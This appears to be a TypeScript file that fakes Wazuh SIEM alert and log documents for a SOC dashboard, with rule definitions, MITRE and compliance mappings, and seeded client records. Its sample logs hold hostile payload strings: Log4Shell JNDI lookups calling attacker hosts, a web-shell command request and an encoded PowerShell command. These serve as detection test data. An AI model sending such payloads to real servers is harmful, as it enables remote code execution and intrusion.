/**
 * FAKE IN-MEMORY DATABASE
 * ========================
 * Accurately mirrors the exact document structure that Wazuh writes to
 * /var/ossec/logs/alerts/alerts.json and then indexes into:
 *   wazuh-alerts-4.x-YYYY.MM.DD   ← alert documents
 *   wazuh-archives-4.x-YYYY.MM.DD ← raw log archive documents
 *
 * Every field name, type, and nesting level matches what a real
 * Wazuh 4.x + OpenSearch / Elasticsearch deployment produces.
 *
 * HOW TO REPLACE WITH REAL OPENSEARCH:
 * ──────────────────────────────────────
 * 1. npm install @opensearch-project/opensearch
 *    or:  npm install @elastic/elasticsearch
 *
 * 2. const client = new Client({ node: process.env.OPENSEARCH_URL,
 *                                 auth: { username, password } });
 *
 * 3. Replace every repository method that reads ALERTS_DB / LOGS_DB
 *    with a real client.search() call using the DSL shown in each comment.
 *
 * KEY DIFFERENCES FROM PREVIOUS VERSION (what was wrong):
 * ─────────────────────────────────────────────────────────
 * ✓ Top-level id  → "1612213124.6448363" format (Unix epoch + sequence),
 *     NOT a UUID. Wazuh generates this, not your app.
 * ✓ timestamp     → top-level field (NOT @timestamp). Wazuh writes
 *     "timestamp", Filebeat adds "@timestamp" when forwarding. Both exist
 *     in the indexed document — use @timestamp for Kibana time filtering,
 *     timestamp for the raw alert value.
 * ✓ rule.id       → string in alerts.json ("5720"), NOT a number.
 * ✓ rule.firedtimes → present on every real alert document.
 * ✓ rule.mail     → boolean, present on every real alert document.
 * ✓ rule.mitre    → only present when rule has MITRE mapping, NOT always.
 * ✓ rule.pci_dss, rule.gdpr, rule.nist_800_53, rule.hipaa, rule.tsc
 *     → compliance arrays present when mapped in the rule definition.
 * ✓ decoder       → { name: string, parent?: string } — always present.
 * ✓ predecoder    → { program_name, timestamp, hostname } — present for
 *     syslog-format logs, absent for JSON-decoded logs.
 * ✓ location      → top-level string on EVERY document (alert and archive).
 * ✓ manager.name  → string only (no nested object), mirrors real output.
 * ✓ data.*        → varies wildly per rule/decoder — no fixed schema.
 *     Wazuh puts whatever the decoder extracted here as flat key-values.
 * ✓ GeoLocation   → stored under data.srcip's geo enrichment, added by
 *     the GeoIP processor in the Filebeat/Logstash pipeline. Field path:
 *     GeoLocation.city_name / GeoLocation.country_name /
 *     GeoLocation.location.lat / GeoLocation.location.lon
 * ✓ source / destination ECS fields → NOT native Wazuh fields. They are
 *     added by the Elastic ECS pipeline (filebeat module or ingest pipeline).
 *     Removed from AlertDocument — they belong in a separate ECS-mapped type.
 * ✓ event.*       → NOT native Wazuh. Added by Filebeat ECS normalization.
 *     Removed from AlertDocument.
 * ✓ threat.*      → NOT native Wazuh. ECS field added by Filebeat.
 *     Removed from AlertDocument.
 * ✓ _soc.*        → your custom SOC workflow fields, NOT from Wazuh.
 *     Correct to keep, but in real OpenSearch you would store these via
 *     a separate update call or in a dedicated soc-workflow-* index.
 * ✓ pipeline_stage → not a Wazuh field. Removed.
 * ✓ tags          → Wazuh does write a tags array but values come from
 *     rule <options> tags, not hardcoded pipeline strings.
 */

// ─── Types ───────────────────────────────────────────────────────────────────
/**
 * ADD THIS BLOCK to your prisma/seed.ts
 * Place it BEFORE the alert generation section (before buildAlert() calls).
 *
 * These 5 clients match the CLIENTS array used in buildAlert():
 *   ['acme-corp', 'bank-dz', 'gov-agency', 'startup-x', 'retail-co']
 */

const CLIENT_SEEDS = [
  {
    slug:           'acme-corp',
    name:           'Acme Corporation',
    shortName:      'Acme',
    industry:       'Manufacturing',
    color:          '#CB5229',
    contactName:    'John Smith',
    contactEmail:   'john.smith@acme-corp.com',
    contactPhone:   '+1-555-0101',
    contractStatus: 'active',
    contractStart:  new Date('2024-01-01'),
    kafkaTopic:     'wazuh-alerts-acme-corp',
    opensearchIndex:'wazuh-alerts-acme-corp-*',
    vpnCidr:        '10.10.1.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.acme-corp' }, output: { topics: 'wazuh-alerts-acme-corp' } },
    isActive:       true,
  },
  {
    slug:           'bank-dz',
    name:           'Banque DZ',
    shortName:      'BankDZ',
    industry:       'Financial Services',
    color:          '#F0BC2C',
    contactName:    'Karim Benzara',
    contactEmail:   'k.benzara@bank-dz.dz',
    contactPhone:   '+213-555-0202',
    contractStatus: 'active',
    contractStart:  new Date('2024-02-15'),
    kafkaTopic:     'wazuh-alerts-bank-dz',
    opensearchIndex:'wazuh-alerts-bank-dz-*',
    vpnCidr:        '10.10.2.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.bank-dz' }, output: { topics: 'wazuh-alerts-bank-dz' } },
    isActive:       true,
  },
  {
    slug:           'gov-agency',
    name:           'Government Agency',
    shortName:      'GovAg',
    industry:       'Public Sector',
    color:          '#1AABBA',
    contactName:    'Marie Dubois',
    contactEmail:   'm.dubois@gov-agency.fr',
    contractStatus: 'active',
    contractStart:  new Date('2024-03-01'),
    kafkaTopic:     'wazuh-alerts-gov-agency',
    opensearchIndex:'wazuh-alerts-gov-agency-*',
    vpnCidr:        '10.10.3.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.gov-agency' }, output: { topics: 'wazuh-alerts-gov-agency' } },
    isActive:       true,
  },
  {
    slug:           'startup-x',
    name:           'Startup X',
    shortName:      'StartupX',
    industry:       'Technology',
    color:          '#10B981',
    contactName:    'Alex Martin',
    contactEmail:   'alex@startup-x.io',
    contractStatus: 'trial',
    contractStart:  new Date('2024-11-01'),
    contractEnd:    new Date('2025-02-01'),
    kafkaTopic:     'wazuh-alerts-startup-x',
    opensearchIndex:'wazuh-alerts-startup-x-*',
    vpnCidr:        '10.10.4.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.startup-x' }, output: { topics: 'wazuh-alerts-startup-x' } },
    isActive:       true,
  },
  {
    slug:           'retail-co',
    name:           'Retail Co',
    shortName:      'Retail',
    industry:       'Retail & E-commerce',
    color:          '#8B5CF6',
    contactName:    'Sophie Laurent',
    contactEmail:   's.laurent@retail-co.fr',
    contactPhone:   '+33-555-0505',
    contractStatus: 'active',
    contractStart:  new Date('2024-04-01'),
    kafkaTopic:     'wazuh-alerts-retail-co',
    opensearchIndex:'wazuh-alerts-retail-co-*',
    vpnCidr:        '10.10.5.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.retail-co' }, output: { topics: 'wazuh-alerts-retail-co' } },
    isActive:       true,
  },
];

// ── In your main() function, add this BEFORE alert seeding: ──────────────────
//
// await prisma.client.deleteMany();   // ← add to your wipe block
//
// console.log('   Inserting 5 clients...');
// await prisma.client.createMany({ data: CLIENT_SEEDS, skipDuplicates: true });
// console.log('   Clients inserted.');

export type Severity = 'critical' | 'high' | 'medium' | 'low' | 'info';
export type AlertStatus = 'new' | 'investigating' | 'resolved' | 'false_positive';
export type SourceType = 'firewall' | 'endpoint' | 'auth' | 'ids' | 'waf' | 'email' | 'cloud';

/**
 * Compliance mapping arrays — present only when the rule defines them.
 * Wazuh supports: pci_dss, gdpr, nist_800_53, hipaa, gpg13, tsc
 */
export interface ComplianceMap {
  pci_dss?: string[];
  gdpr?: string[];
  nist_800_53?: string[];
  hipaa?: string[];
  gpg13?: string[];
  tsc?: string[];
}

/**
 * MITRE ATT&CK mapping — only present when the rule has a mitre block.
 * All three fields are string arrays.
 */
export interface MitreInfo {
  id: string[];        // technique IDs  e.g. ["T1110.001"]
  tactic: string[];    // tactic names   e.g. ["Credential Access"]
  technique: string[]; // technique names e.g. ["Brute Force: Password Guessing"]
}

/**
 * GeoIP enrichment added by the Filebeat GeoIP processor.
 * Stored under GeoLocation (capital G, capital L) in the indexed document.
 */
export interface GeoLocation {
  city_name: string;
  country_name: string;
  country_iso_code: string;
  region_name: string;
  location: { lat: number; lon: number };
}

/**
 * The decoder block — always present on every Wazuh alert.
 * predecoder is present only for syslog-style logs.
 */
export interface DecoderInfo {
  name: string;
  parent?: string; // e.g. "sshd" for a child decoder
}

export interface PredecoderInfo {
  program_name: string;  // e.g. "sshd", "sudo", "kernel"
  timestamp: string;     // raw syslog timestamp e.g. "May 20 12:00:52"
  hostname: string;      // agent hostname
}

/**
 * Real Wazuh alert document — mirrors alerts.json exactly.
 *
 * After Filebeat forwards this to OpenSearch/Elasticsearch the document
 * gains two additional top-level fields:
 *   @timestamp  — ISO 8601, added by Filebeat (same value as timestamp)
 *   _index      — "wazuh-alerts-4.x-2024.11.14"
 *
 * ECS fields (source.*, destination.*, event.*, threat.*) are NOT present
 * unless you run the Elastic SIEM ECS pipeline on top of Wazuh.
 */
export interface AlertDocument {
  // ── Wazuh alert identity
  id: string;               // "<unix_seconds>.<sequence>"  e.g. "1716206454.722325"
  timestamp: string;        // ISO 8601 from Wazuh  e.g. "2024-05-20T12:00:54.149+0000"
  '@timestamp': string;     // Added by Filebeat — same value, used by Kibana

  // ── Rule that fired
  rule: {
    id: string;             // string, NOT number  e.g. "5720"
    level: number;          // 1–15
    description: string;
    groups: string[];
    firedtimes: number;     // how many times this rule fired in the time window
    mail: boolean;          // whether an email was sent
    mitre?: MitreInfo;      // only present when rule has MITRE mapping
    info?: string;          // optional CVE or extra info string
  } & ComplianceMap;        // pci_dss, gdpr, etc. merged at the rule level

  // ── Agent that detected the event
  agent: {
    id: string;             // zero-padded e.g. "001", "000" = manager itself
    name: string;           // hostname of the agent
    ip: string;             // agent IP as registered in Wazuh
  };

  // ── Wazuh manager
  manager: {
    name: string;           // hostname of the Wazuh manager
  };

  // ── Decoder used to parse the log
  decoder: DecoderInfo;
  predecoder?: PredecoderInfo; // present for syslog-format logs only

  // ── Extracted data fields (flat, varies per decoder — no fixed schema)
  data: Record<string, string>; // e.g. { srcip, dstip, srcport, dstport, url, ... }

  // ── GeoIP enrichment (added by Filebeat GeoIP processor)
  GeoLocation?: GeoLocation;

  // ── Log source
  location: string;         // e.g. "/var/log/auth.log", "journald", "WinEvtLog"

  // ── The exact raw log line that triggered the rule
  full_log: string;

  // ── SOC workflow metadata (YOUR custom fields — not from Wazuh)
  // In real OpenSearch, store these with a partial update:
  //   client.update({ index, id, body: { doc: { _soc: {...} } } })
  _soc: {
    clientId: string;
    status: AlertStatus;
    assignee: string | null;
    notes: string;
    escalated: boolean;
    createdAt: string;
    updatedAt: string;
  };
}

/**
 * Raw archive document from wazuh-archives-4.x-*
 * Same structure as AlertDocument but without rule.level >= threshold
 * so it may not have a full rule block — just location + full_log + agent.
 * The _alert_correlation block is YOUR addition, not from Wazuh.
 */
export interface LogDocument {
  id: string;
  timestamp: string;
  '@timestamp': string;
  agent: { id: string; name: string; ip: string };
  manager: { name: string };
  rule: {
    id: string;
    level: number;
    description: string;
    groups: string[];
    firedtimes: number;
    mail: boolean;
  };
  decoder: DecoderInfo;
  predecoder?: PredecoderInfo;
  data: Record<string, string>;
  location: string;
  full_log: string;

  // YOUR correlation metadata — not from Wazuh
  _alert_correlation: {
    alert_id: string;
    correlation_type: 'trigger' | 'context' | 'related';
  };
}

// ─── Helpers ──────────────────────────────────────────────────────────────────

const rand    = (a: number, b: number) => Math.floor(Math.random() * (b - a + 1)) + a;
const pick    = <T>(arr: T[]): T => arr[rand(0, arr.length - 1)];
const randIp  = () => `${rand(1,254)}.${rand(0,255)}.${rand(0,255)}.${rand(1,254)}`;
const randSeq = () => `${Math.floor(Date.now() / 1000) - rand(0, 604800)}.${rand(100000, 9999999)}`;
const ago     = (ms: number) => new Date(Date.now() - ms).toISOString();

const CLIENTS = ['acme-corp', 'bank-dz', 'gov-agency', 'startup-x', 'retail-co'];
const MANAGERS = ['wazuh-manager-01', 'wazuh-server', 'wazuhserver'];
const AGENT_NAMES = ['web-prod-01', 'db-master', 'api-gw-02', 'worker-03', 'bastion-host', 'ldap-srv', 'vpn-gw', 'win-dc-01', 'win-workstation-12'];

const RULE_DEFINITIONS = [
  {
    id: '5720', level: 12,
    description: 'Multiple SSH authentication failures (brute force)',
    groups: ['authentication', 'sshd', 'invalid_login'],
    decoder: { name: 'sshd' }, isWindows: false,
    mitre: { id: ['T1110.001'], tactic: ['Credential Access'], technique: ['Brute Force: Password Guessing'] },
    pci_dss: ['10.2.4', '10.2.5'], nist_800_53: ['AC.7', 'AU.14'],
    gdpr: ['IV_35.7.d', 'IV_32.2'], tsc: ['CC6.1', 'CC6.8'],
  },
  {
    id: '60020', level: 15,
    description: 'Mimikatz-like LSASS access detected',
    groups: ['windows', 'credential_access', 'attack'],
    decoder: { name: 'windows_eventchannel' }, isWindows: true,
    mitre: { id: ['T1003.001'], tactic: ['Credential Access'], technique: ['OS Credential Dumping: LSASS Memory'] },
    pci_dss: ['11.4'], nist_800_53: ['SI.4'], tsc: ['CC6.1', 'CC6.8', 'CC7.2', 'CC7.3'],
  },
  {
    id: '31120', level: 13,
    description: 'Log4Shell exploitation attempt',
    groups: ['web', 'exploit', 'attack'],
    decoder: { name: 'web-accesslog' }, isWindows: false,
    mitre: { id: ['T1190'], tactic: ['Initial Access'], technique: ['Exploit Public-Facing Application'] },
    pci_dss: ['11.4', '6.5'], gdpr: ['IV_35.7.d'], nist_800_53: ['SI.4', 'SI.2'],
  },
  {
    id: '555', level: 15,
    description: 'Ransomware behavior — mass file modification detected',
    groups: ['malware', 'fim', 'attack'],
    decoder: { name: 'ossec' }, isWindows: false,
    mitre: { id: ['T1486'], tactic: ['Impact'], technique: ['Data Encrypted for Impact'] },
    pci_dss: ['11.4'], gdpr: ['IV_35.7.d'], tsc: ['CC7.2', 'CC7.3'],
  },
  {
    id: '4152', level: 8,
    description: 'Port scan detected from external IP',
    groups: ['firewall', 'network', 'scan'],
    decoder: { name: 'iptables' }, isWindows: false,
    mitre: { id: ['T1046'], tactic: ['Discovery'], technique: ['Network Service Discovery'] },
    nist_800_53: ['SI.4'],
  },
  {
    id: '31106', level: 11,
    description: 'Web shell upload detected',
    groups: ['web', 'persistence', 'attack'],
    decoder: { name: 'web-accesslog' }, isWindows: false,
    mitre: { id: ['T1505.003'], tactic: ['Persistence'], technique: ['Server Software Component: Web Shell'] },
    pci_dss: ['11.4', '6.5'], nist_800_53: ['SI.4'],
  },
  {
    id: '60010', level: 12,
    description: 'PowerShell encoded command executed',
    groups: ['windows', 'execution', 'attack'],
    decoder: { name: 'windows_eventchannel' }, isWindows: true,
    mitre: { id: ['T1059.001'], tactic: ['Execution'], technique: ['Command and Scripting Interpreter: PowerShell'] },
    pci_dss: ['11.4'], tsc: ['CC6.8', 'CC7.2'],
  },
  {
    id: '80792', level: 10,
    description: '/etc/passwd modified by non-root process',
    groups: ['linux', 'fim', 'syscheck'],
    decoder: { name: 'ossec' }, isWindows: false,
    mitre: { id: ['T1098'], tactic: ['Persistence'], technique: ['Account Manipulation'] },
    pci_dss: ['11.5', '10.5'], gdpr: ['IV_32.2'],
  },
  {
    id: '92100', level: 10,
    description: 'Crypto-miner process detected',
    groups: ['malware', 'impact'],
    decoder: { name: 'ossec' }, isWindows: false,
    mitre: { id: ['T1496'], tactic: ['Impact'], technique: ['Resource Hijacking'] },
    nist_800_53: ['SI.4'],
  },
  {
    id: '40101', level: 12,
    description: 'System user successfully logged in to the system',
    groups: ['syslog', 'attacks', 'invalid_login'],
    decoder: { name: 'sshd' }, isWindows: false,
    mitre: { id: ['T1078'], tactic: ['Defense Evasion', 'Persistence', 'Privilege Escalation', 'Initial Access'], technique: ['Valid Accounts'] },
    pci_dss: ['10.2.4', '10.2.5'], gdpr: ['IV_35.7.d', 'IV_32.2'],
    hipaa: ['164.312.b'], nist_800_53: ['AU.14', 'AC.7'], tsc: ['CC6.1', 'CC6.8', 'CC7.2', 'CC7.3'],
  },
  {
    id: '2501', level: 5,
    description: 'User login failed (PAM)',
    groups: ['authentication', 'pam'],
    decoder: { name: 'pam', parent: 'pam' }, isWindows: false,
    pci_dss: ['10.2.4', '10.2.5'], gdpr: ['IV_35.7.d'],
  },
  {
    id: '550', level: 7,
    description: 'Integrity checksum changed',
    groups: ['ossec', 'syscheck', 'syscheck_entry_modified'],
    decoder: { name: 'ossec' }, isWindows: false,
    pci_dss: ['11.5'], gdpr: ['IV_32.2'], nist_800_53: ['SI.7'],
  },
];

// Real raw log templates matching each rule's decoder
const RAW_LOG_TEMPLATES: Record<string, string[]> = {
  '5720': [
    'Dec 15 03:42:11 web-prod-01 sshd[12345]: Failed password for invalid user admin from 185.220.101.12 port 43210 ssh2',
    'Dec 15 03:42:13 web-prod-01 sshd[12345]: Failed password for root from 185.220.101.12 port 43211 ssh2',
    'Dec 15 03:42:15 web-prod-01 sshd[12345]: error: maximum authentication attempts exceeded for invalid user admin from 185.220.101.12 port 43212 ssh2 [preauth]',
  ],
  '60020': [
    'System[4688]: A new process has been created. Subject: Security ID: S-1-5-18 Process Information: New Process Name: C:\\Users\\john\\AppData\\Local\\Temp\\m64.exe',
    'Security[10]: Process Open: Target: lsass.exe GrantedAccess: 0x1fffff',
  ],
  '31120': [
    '192.168.0.50 - - [15/Dec/2024:03:44:11 +0000] "GET / HTTP/1.1" 200 1234 "-" "${jndi:ldap://185.220.0.1/exploit}"',
    '10.0.0.5 - - [15/Dec/2024:04:01:22 +0000] "POST /api/search HTTP/1.1" 500 - "-" "Mozilla/5.0 ${jndi:dns://attacker.com/log4j}"',
  ],
  '555': [
    'ossec: Integrity checksum changed for: /home/john/Documents/report.docx',
    'ossec: FIM inode changed: /home/john/Desktop/budget.xlsx renamed to /home/john/Desktop/budget.xlsx.locked',
    'ossec: FIM mass change detected: 47 files modified in /home/john/ within 10 seconds',
  ],
  '31106': [
    '10.4.0.22 - - [14/Nov/2024:09:12:44 +0000] "POST /upload.php HTTP/1.1" 200 512 "-" "curl/7.68.0"',
    '10.4.0.22 - - [14/Nov/2024:09:12:51 +0000] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 42 "-" "curl/7.68.0"',
  ],
  '60010': [
    'WinEvtLog: Security: AUDIT_SUCCESS(4688): Microsoft-Windows-Security-Auditing: (no user): no domain: win-dc-01: powershell.exe -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==',
  ],
  '80792': [
    'ossec: File added to the database: /etc/passwd',
    'ossec: Integrity checksum changed for: /etc/passwd Old md5sum was: "abc123". New md5sum is: "def456".',
  ],
  '4152': [
    'kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:11:22:33:44:55 SRC=185.220.101.47 DST=10.0.0.1 LEN=44 TOS=0x00 PREC=0x00 TTL=51 ID=12345 PROTO=TCP SPT=49812 DPT=22 WINDOW=1024 RES=0x00 SYN URGP=0',
    'Dec 15 03:50:01 bastion-host kernel: [UFW BLOCK] IN=eth0 SRC=45.142.212.100 DST=10.0.0.1 PROTO=TCP DPT=3389 SYN',
  ],
  '92100': [
    'Dec 15 10:11:02 worker-03 systemd[1]: xmrig.service: Started XMRig CPU miner',
    'Dec 15 10:11:05 worker-03 kernel: xmrig[8821]: stratum+tcp://pool.minexmr.com:443',
  ],
  '40101': [
    'May 20 12:00:52 ubuntulab2204 sshd[11279]: Accepted password for john.doe from 172.28.8.190 port 55348 ssh2',
    'May 20 14:33:01 api-gw-02 sshd[3312]: Accepted publickey for deploy from 10.10.0.5 port 60122 ssh2',
  ],
  '2501': [
    'Dec 15 08:02:17 ldap-srv sshd[2201]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=192.168.1.50 user=admin',
  ],
  '550': [
    'ossec: Integrity checksum changed for: /etc/shadow\nOld md5sum was: "e10adc3949ba59abbe56e057f20f883e"\nNew md5sum is: "d8578edf8458ce06fbc5bb76a58c5ca4".',
  ],
};

// Data payloads per decoder type — mirrors what Wazuh extracts
function makeData(ruleId: string, srcIp: string, dstIp: string): Record<string, string> {
  const port = () => String(rand(1024, 65535));
  const dstPort = () => String(pick([22, 80, 443, 3306, 5432, 8080, 3389, 445]));
  const user = () => pick(['admin', 'root', 'john.doe', 'svc-backup', 'ubuntu', 'deploy', 'jenkins']);

  const payloads: Record<string, Record<string, string>> = {
    '5720':  { srcip: srcIp, srcport: port(), dstport: '22', dstip: dstIp, id: String(rand(1000,9999)) },
    '60020': { srcip: srcIp, win: { ...{ TargetImage: 'C:\\Windows\\System32\\lsass.exe', GrantedAccess: '0x1fffff', SourceImage: 'C:\\Users\\john\\AppData\\Local\\Temp\\m64.exe' } } as any },
    '31120': { srcip: srcIp, id: String(rand(1000,9999)), url: '/api/v1/search', protocol: 'GET', status: '200' },
    '31106': { srcip: srcIp, url: '/uploads/shell.php', protocol: 'POST', status: '200' },
    '60010': { srcip: srcIp, win: { ...{ CommandLine: 'powershell.exe -EncodedCommand JABjAGwA...', ParentCommandLine: 'explorer.exe' } } as any },
    '555':   { file: pick(['/home/john/Documents', '/var/www/html', '/home/john/Desktop']), mode: 'realtime' },
    '4152':  { srcip: srcIp, dstip: dstIp, srcport: port(), dstport: dstPort(), protocol: 'TCP' },
    '80792': { file: '/etc/passwd' },
    '92100': { srcip: srcIp, process: 'xmrig', pid: String(rand(1000, 9999)) },
    '40101': { srcip: srcIp, dstport: '22', user: user() },
    '2501':  { srcip: srcIp, user: user(), tty: 'ssh' },
    '550':   { file: pick(['/etc/shadow', '/etc/passwd', '/etc/hosts', '/var/www/html/index.php']) },
  };
  return payloads[ruleId] ?? { srcip: srcIp };
}

// Predecoder is only present for syslog-format logs
function makePredecoder(agentName: string, isWindows: boolean): PredecoderInfo | undefined {
  if (isWindows) return undefined; // Windows event channel logs don't have predecoder
  const months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
  const now = new Date();
  return {
    program_name: pick(['sshd', 'sudo', 'pam_unix', 'kernel', 'systemd', 'ossec']),
    timestamp: `${months[now.getMonth()]} ${now.getDate()} ${String(now.getHours()).padStart(2,'0')}:${String(now.getMinutes()).padStart(2,'0')}:${String(now.getSeconds()).padStart(2,'0')}`,
    hostname: agentName,
  };
}

function makeSevLabel(level: number): Severity {
  if (level === 15) return 'critical';
  if (level >= 10)  return 'high';
  if (level >= 7)   return 'medium';
  if (level >= 4)   return 'low';
  return 'info';
}

function makeSourceType(groups: string[]): SourceType {
  if (groups.includes('firewall') || groups.includes('network')) return 'firewall';
  if (groups.includes('windows') || groups.includes('linux'))    return 'endpoint';
  if (groups.includes('authentication') || groups.includes('sshd') || groups.includes('pam')) return 'auth';
  if (groups.includes('exploit') || groups.includes('malware'))  return 'ids';
  if (groups.includes('web'))  return 'waf';
  return 'endpoint';
}

// ─── Generate alert documents ─────────────────────────────────────────────────

function makeAlert(overrides: Partial<AlertDocument> = {}): AlertDocument {
  const ruleDef   = pick(RULE_DEFINITIONS);
  const clientId  = pick(CLIENTS);
  const agentId   = String(rand(1, 50)).padStart(3, '0');
  const agentName = pick(AGENT_NAMES);
  const agentIp   = `10.${rand(0,10)}.${rand(0,10)}.${rand(1,254)}`;
  const srcIp     = randIp();
  const dstIp     = agentIp;
  const ts        = ago(rand(0, 86400000 * 7));
  const alertId   = randSeq();

  // Build the rule object — only add mitre/compliance if the definition has them
  const rule: AlertDocument['rule'] = {
    id:          ruleDef.id,
    level:       ruleDef.level,
    description: ruleDef.description,
    groups:      ruleDef.groups,
    firedtimes:  rand(1, 15),
    mail:        ruleDef.level >= 12,
    ...(ruleDef.mitre    ? { mitre:       ruleDef.mitre }        : {}),
    ...(ruleDef.pci_dss  ? { pci_dss:     ruleDef.pci_dss }     : {}),
    ...(ruleDef.gdpr     ? { gdpr:        ruleDef.gdpr }         : {}),
    ...(ruleDef.nist_800_53 ? { nist_800_53: ruleDef.nist_800_53 } : {}),
    ...(ruleDef.hipaa    ? { hipaa:       ruleDef.hipaa }        : {}),
    ...(ruleDef.tsc      ? { tsc:         ruleDef.tsc }          : {}),
  };

  const geo: GeoLocation = {
    city_name:        pick(['Moscow', 'Shanghai', 'Tehran', 'Amsterdam', 'Bucharest', 'Lagos', 'Pyongyang']),
    country_name:     pick(['Russia', 'China', 'Iran', 'Netherlands', 'Romania', 'Nigeria', 'North Korea']),
    country_iso_code: pick(['RU', 'CN', 'IR', 'NL', 'RO', 'NG', 'KP']),
    region_name:      pick(['Moscow Oblast', 'Zhejiang', 'Tehran Province', 'North Holland', 'Ilfov']),
    location:         { lat: rand(-70, 70) + Math.random(), lon: rand(-150, 150) + Math.random() },
  };

  return {
    id:           alertId,
    timestamp:    ts,
    '@timestamp': ts,

    rule,

    agent: { id: agentId, name: agentName, ip: agentIp },
    manager: { name: pick(MANAGERS) },

    decoder:    ruleDef.decoder,
    predecoder: makePredecoder(agentName, ruleDef.isWindows),

    data:        makeData(ruleDef.id, srcIp, dstIp),
    GeoLocation: geo,

    location: pick([
      '/var/log/auth.log',
      '/var/log/syslog',
      '/var/log/nginx/access.log',
      '/var/log/apache2/access.log',
      'WinEvtLog:Security',
      'WinEvtLog:Application',
      'journald',
      '/var/ossec/logs/active-responses.log',
    ]),

    full_log: pick(RAW_LOG_TEMPLATES[ruleDef.id] ?? [`Generic event from agent ${agentName} src=${srcIp}`]),

    _soc: {
      clientId,
      status:    pick(['new', 'new', 'new', 'investigating', 'resolved', 'false_positive']),
      assignee:  pick([null, null, 'alice@soc.io', 'bob@soc.io']),
      notes:     '',
      escalated: false,
      createdAt: ts,
      updatedAt: ts,
    },

    ...overrides,
  };
}

// ─── Generate correlated log documents ───────────────────────────────────────

function makeLogsForAlert(alert: AlertDocument): LogDocument[] {
  const alertTime  = new Date(alert['@timestamp']).getTime();
  const agentName  = alert.agent.name;
  const srcIp      = alert.data.srcip ?? '0.0.0.0';

  const months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
  const fmtSyslog = (d: Date) =>
    `${months[d.getMonth()]} ${String(d.getDate()).padStart(2,' ')} ${String(d.getHours()).padStart(2,'0')}:${String(d.getMinutes()).padStart(2,'0')}:${String(d.getSeconds()).padStart(2,'0')}`;

  // 1. Trigger log — the exact event that fired the rule
  const triggerTs = alert.timestamp;
  const trigger: LogDocument = {
    id:           `${Math.floor(alertTime / 1000)}.${rand(100, 999)}`,
    timestamp:    triggerTs,
    '@timestamp': triggerTs,
    agent:        { id: alert.agent.id, name: agentName, ip: alert.agent.ip },
    manager:      alert.manager,
    rule:         { id: alert.rule.id, level: alert.rule.level, description: alert.rule.description, groups: alert.rule.groups, firedtimes: 1, mail: alert.rule.mail },
    decoder:      alert.decoder,
    predecoder:   alert.predecoder,
    data:         { ...alert.data },
    location:     alert.location,
    full_log:     alert.full_log,
    _alert_correlation: { alert_id: alert.id, correlation_type: 'trigger' },
  };

  // 2. Context logs — same agent, same location, 1–5 min before the alert
  const contextLogs: LogDocument[] = Array(rand(2, 4)).fill(null).map(() => {
    const d = new Date(alertTime - rand(60000, 300000));
    const ts = d.toISOString();
    return {
      id:           `${Math.floor(d.getTime() / 1000)}.${rand(100, 999)}`,
      timestamp:    ts,
      '@timestamp': ts,
      agent:        { id: alert.agent.id, name: agentName, ip: alert.agent.ip },
      manager:      alert.manager,
      rule:         { id: String(rand(1000, 4099)), level: rand(1, 5), description: pick(['Normal user logon', 'Process started', 'File accessed', 'DNS query', 'Service started', 'Cron job executed']), groups: ['syslog'], firedtimes: 1, mail: false },
      decoder:      { name: pick(['sshd', 'pam', 'ossec', 'syslog']) },
      predecoder:   { program_name: pick(['sshd', 'sudo', 'bash', 'cron', 'systemd']), timestamp: fmtSyslog(d), hostname: agentName },
      data:         { srcip: srcIp, user: alert.data.user ?? 'unknown', program: pick(['sshd', 'sudo', 'bash', 'cron', 'systemd']) },
      location:     alert.location,
      full_log:     pick([
        `${fmtSyslog(d)} ${agentName} sshd[${rand(1000,9999)}]: Connection from ${srcIp} port ${rand(1024,65535)}`,
        `${fmtSyslog(d)} ${agentName} sudo:  ${alert.data.user ?? 'user'} : TTY=pts/0 ; PWD=/home/${alert.data.user ?? 'user'} ; USER=root ; COMMAND=/bin/bash`,
        `${fmtSyslog(d)} ${agentName} CRON[${rand(1000,9999)}]: (root) CMD (/usr/bin/backup.sh)`,
        `${fmtSyslog(d)} ${agentName} kernel: [UFW BLOCK] IN=eth0 SRC=${srcIp} DST=${alert.agent.ip} PROTO=TCP`,
      ]),
      _alert_correlation: { alert_id: alert.id, correlation_type: 'context' },
    };
  });

  // 3. Related logs — same srcip, different agent (lateral movement signal)
  const relatedLogs: LogDocument[] = Array(rand(1, 2)).fill(null).map(() => {
    const d  = new Date(alertTime - rand(0, 600000));
    const ts = d.toISOString();
    const otherAgent = pick(['proxy-01', 'vpn-gw', 'mail-srv', 'win-dc-01']);
    return {
      id:           `${Math.floor(d.getTime() / 1000)}.${rand(100, 999)}`,
      timestamp:    ts,
      '@timestamp': ts,
      agent:        { id: String(rand(51, 99)).padStart(3, '0'), name: otherAgent, ip: randIp() },
      manager:      alert.manager,
      rule:         { id: String(rand(4100, 4200)), level: rand(3, 7), description: 'Connection from suspicious source IP', groups: ['firewall', 'network'], firedtimes: 1, mail: false },
      decoder:      { name: 'iptables' },
      predecoder:   { program_name: 'kernel', timestamp: fmtSyslog(d), hostname: otherAgent },
      data:         { srcip: srcIp, dstip: randIp(), dstport: String(rand(1, 65535)), protocol: 'TCP' },
      location:     'firewall-syslog',
      full_log:     `${fmtSyslog(d)} ${otherAgent} kernel: [UFW BLOCK] IN=eth0 SRC=${srcIp} DST=${randIp()} PROTO=TCP DPT=${rand(1,65535)} SYN`,
      _alert_correlation: { alert_id: alert.id, correlation_type: 'related' },
    };
  });

  return [trigger, ...contextLogs, ...relatedLogs];
}

// ─── Build in-memory "indexes" ────────────────────────────────────────────────

export const ALERTS_DB: AlertDocument[] = Array(80).fill(null).map(() => makeAlert());

const LOGS_MAP = new Map<string, LogDocument[]>();
ALERTS_DB.forEach(alert => LOGS_MAP.set(alert.id, makeLogsForAlert(alert)));
export const LOGS_DB = LOGS_MAP;

